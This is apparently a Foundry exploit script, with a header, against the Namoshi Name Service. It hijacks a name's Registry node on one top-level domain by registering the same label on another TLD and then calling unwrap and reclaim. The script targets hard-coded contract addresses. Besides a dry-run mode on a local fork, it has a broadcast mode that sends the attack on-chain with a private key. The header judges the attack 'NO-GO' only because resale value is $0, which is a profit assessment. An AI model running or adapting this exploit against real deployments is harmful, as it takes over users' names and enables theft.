// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

// EX-408 Namoshi Name Service cross-TLD shared BaseRegistrar token takeover.
//
// VERDICT: NO-GO. The bug is live and fork-verified (register same label on .btc,
// unwrap .btc, reclaim .citrea Registry node), but there is no observable exit market
// for Namoshi names: live registration costs $12 (6-char) to $50 (3-char) in cBTC and
// name control has no DEX/marketplace bid, so realizable value is $0.
//
// This script is a guarded audit reproduction. Default PHASE=dryrun simulates commit,
// 20s warp, register, unwrap, reclaim on a local fork; no key, no broadcast.
// Broadcast requires run.sh gates: PRIVATE_KEY in env, CONFIRM_BROADCAST, ACKNOWLEDGE_NO_GO.
// No keys or secrets are stored in this file.

interface Vm {
    function envOr(string calldata name, string calldata defaultValue) external view returns (string memory);
    function envOr(string calldata name, uint256 defaultValue) external view returns (uint256);
    function envOr(string calldata name, address defaultValue) external view returns (address);
    function envUint(string calldata name) external view returns (uint256);
    function addr(uint256 privateKey) external returns (address);
    function deal(address who, uint256 newBalance) external;
    function warp(uint256 newTimestamp) external;
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
    function startPrank(address msgSender) external;
    function stopPrank() external;
}

interface IController {
    function rentPrice(string calldata name, uint256 duration, bool isBTC) external view returns (uint256, uint256);
    function makeCommitment(
        string calldata name,
        address owner,
        uint256 duration,
        bytes32 secret,
        address resolver,
        bytes[] calldata data,
        bool reverseRecord,
        uint16 fuses,
        bool isBTC
    ) external pure returns (bytes32);
    function commit(bytes32 commitment) external;
    function register(
        string calldata name,
        address owner,
        uint256 duration,
        bytes32 secret,
        address resolver,
        bytes[] calldata data,
        bool reverseRecord,
        uint16 fuses,
        bool isBTC
    ) external payable;
}

interface IRegistry {
    function owner(bytes32 node) external view returns (address);
    function resolver(bytes32 node) external view returns (address);
}

interface IBaseRegistrar {
    function ownerOf(uint256 id) external view returns (address);
    function nameExpires(uint256 id, bool isBTC) external view returns (uint256);
    function available(uint256 id, bool isBTC) external view returns (bool);
}

contract NamoshiCrossTld {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant REGISTRY = 0x9fA2e2370dF8014EE485172bF79d10D6756034A8;
    address constant BASEREG = 0xDB814a8C706e040F6615F37509ae3a38721577e8;
    address constant CONTROLLER = 0xa08728ca65b6b980059dB463AD2714dfffa848cf;
    address constant NAME_WRAPPER = 0xd141a197c8A68D9175C201229ae3bf5a7972e8b1;
    address constant RESOLVER = 0x716342C3231A50B55522F16f55ed76B5Bf29df76;

    bytes32 constant BTC_ROOT = 0xf702f1b03281458158bc938ae02bb9e415467e8a03af28a2c5e55b6a55192b77;
    bytes32 constant CITREA_ROOT = 0x45e2eb5062b833c50fa834c0e45b3051fe61426b0a0a4d9e6b19239b600a033d;

    // Deployed NameWrapper selector 0x0222b979 takes (uint256 labelhash, address registrant, address controller, bool isBTC).
    bytes4 constant UNWRAP_SELECTOR = 0x0222b979;
    // BaseRegistrar reclaim(uint256 id, address owner, bool isBTC) selector 0xaacbefce.
    bytes4 constant RECLAIM_SELECTOR = 0xaacbefce;

    event log_named_string(string key, string val);
    event log_named_uint(string key, uint256 val);
    event log_named_address(string key, address val);

    function _eq(string memory a, string memory b) internal pure returns (bool) {
        return keccak256(bytes(a)) == keccak256(bytes(b));
    }

    function _namehash(bytes32 root, bytes32 labelhash) internal pure returns (bytes32) {
        return keccak256(abi.encodePacked(root, labelhash));
    }

    function run() external {
        string memory phase = vm.envOr("PHASE", string("dryrun"));
        bool broadcastMode = _eq(vm.envOr("CONFIRM_BROADCAST", string("NO")), "YES_I_UNDERSTAND_EX408");
        string memory label = vm.envOr("LABEL", string("unique"));
        uint256 duration = vm.envOr("DURATION", uint256(365 days));
        address resolver = vm.envOr("RESOLVER", RESOLVER);
        uint256 isBTCu = vm.envOr("IS_BTC", uint256(1));
        bool isBTC = isBTCu != 0;
        uint16 fuses = uint16(vm.envOr("FUSES", uint256(0)));
        uint256 secretU = vm.envOr("SECRET_HASH", uint256(0));
        bytes32 secret = secretU == 0 ? keccak256("EX408_DEMO_SECRET_DO_NOT_USE") : bytes32(secretU);

        address attacker;
        if (broadcastMode) {
            require(secretU != 0, "set SECRET_HASH to a fresh 32-byte secret for broadcast");
            uint256 pk = vm.envUint("PRIVATE_KEY");
            attacker = vm.addr(pk);
            vm.startBroadcast(pk);
        } else {
            attacker = vm.envOr("ATTACKER", address(0x000000000000000000000000000000000000dEaD));
            vm.deal(attacker, 1 ether);
            vm.startPrank(attacker);
        }

        bytes32 labelhash = keccak256(bytes(label));
        bytes32 targetRoot = isBTC ? CITREA_ROOT : BTC_ROOT;
        bytes32 targetNode = _namehash(targetRoot, labelhash);
        bytes32 registeredNode = _namehash(isBTC ? BTC_ROOT : CITREA_ROOT, labelhash);

        IController ctrl = IController(CONTROLLER);
        IRegistry reg = IRegistry(REGISTRY);
        IBaseRegistrar base = IBaseRegistrar(BASEREG);

        bytes[] memory data = new bytes[](0);
        bytes32 commitment = ctrl.makeCommitment(label, attacker, duration, secret, resolver, data, false, fuses, isBTC);
        emit log_named_address("attacker", attacker);
        emit log_named_string("phase", phase);
        log_named_bytes32_dummy(commitment);

        if (_eq(phase, "dryrun") || _eq(phase, "commit")) {
            require(base.available(uint256(labelhash), isBTC), "label not available on registration TLD");
            ctrl.commit(commitment);
            emit log_named_uint("committed_at", block.timestamp);
            if (_eq(phase, "dryrun")) {
                vm.warp(block.timestamp + 20);
            }
        }

        if (_eq(phase, "dryrun") || _eq(phase, "execute")) {
            require(base.available(uint256(labelhash), isBTC), "label became unavailable");
            (uint256 price, ) = ctrl.rentPrice(label, duration, isBTC);
            emit log_named_uint("rent_price_wei", price);
            ctrl.register{value: price}(label, attacker, duration, secret, resolver, data, false, fuses, isBTC);

            (bool ok, ) = NAME_WRAPPER.call(
                abi.encodeWithSelector(UNWRAP_SELECTOR, uint256(labelhash), attacker, attacker, isBTC)
            );
            require(ok, "unwrap failed");
            (ok, ) = BASEREG.call(
                abi.encodeWithSelector(RECLAIM_SELECTOR, uint256(labelhash), attacker, !isBTC)
            );
            require(ok, "reclaim failed");
            require(reg.owner(targetNode) == attacker, "target Registry owner not attacker");
            emit log_named_address("target_registry_owner_after", reg.owner(targetNode));
            emit log_named_address("target_resolver_after", reg.resolver(targetNode));
            emit log_named_address("registered_ld_registry_owner_after", reg.owner(registeredNode));
        }

        if (broadcastMode) {
            vm.stopBroadcast();
        } else {
            vm.stopPrank();
        }
    }

    event LogBytes32(string key, bytes32 val);
    function log_named_bytes32_dummy(bytes32 v) internal {
        emit LogBytes32("commitment", v);
    }
}
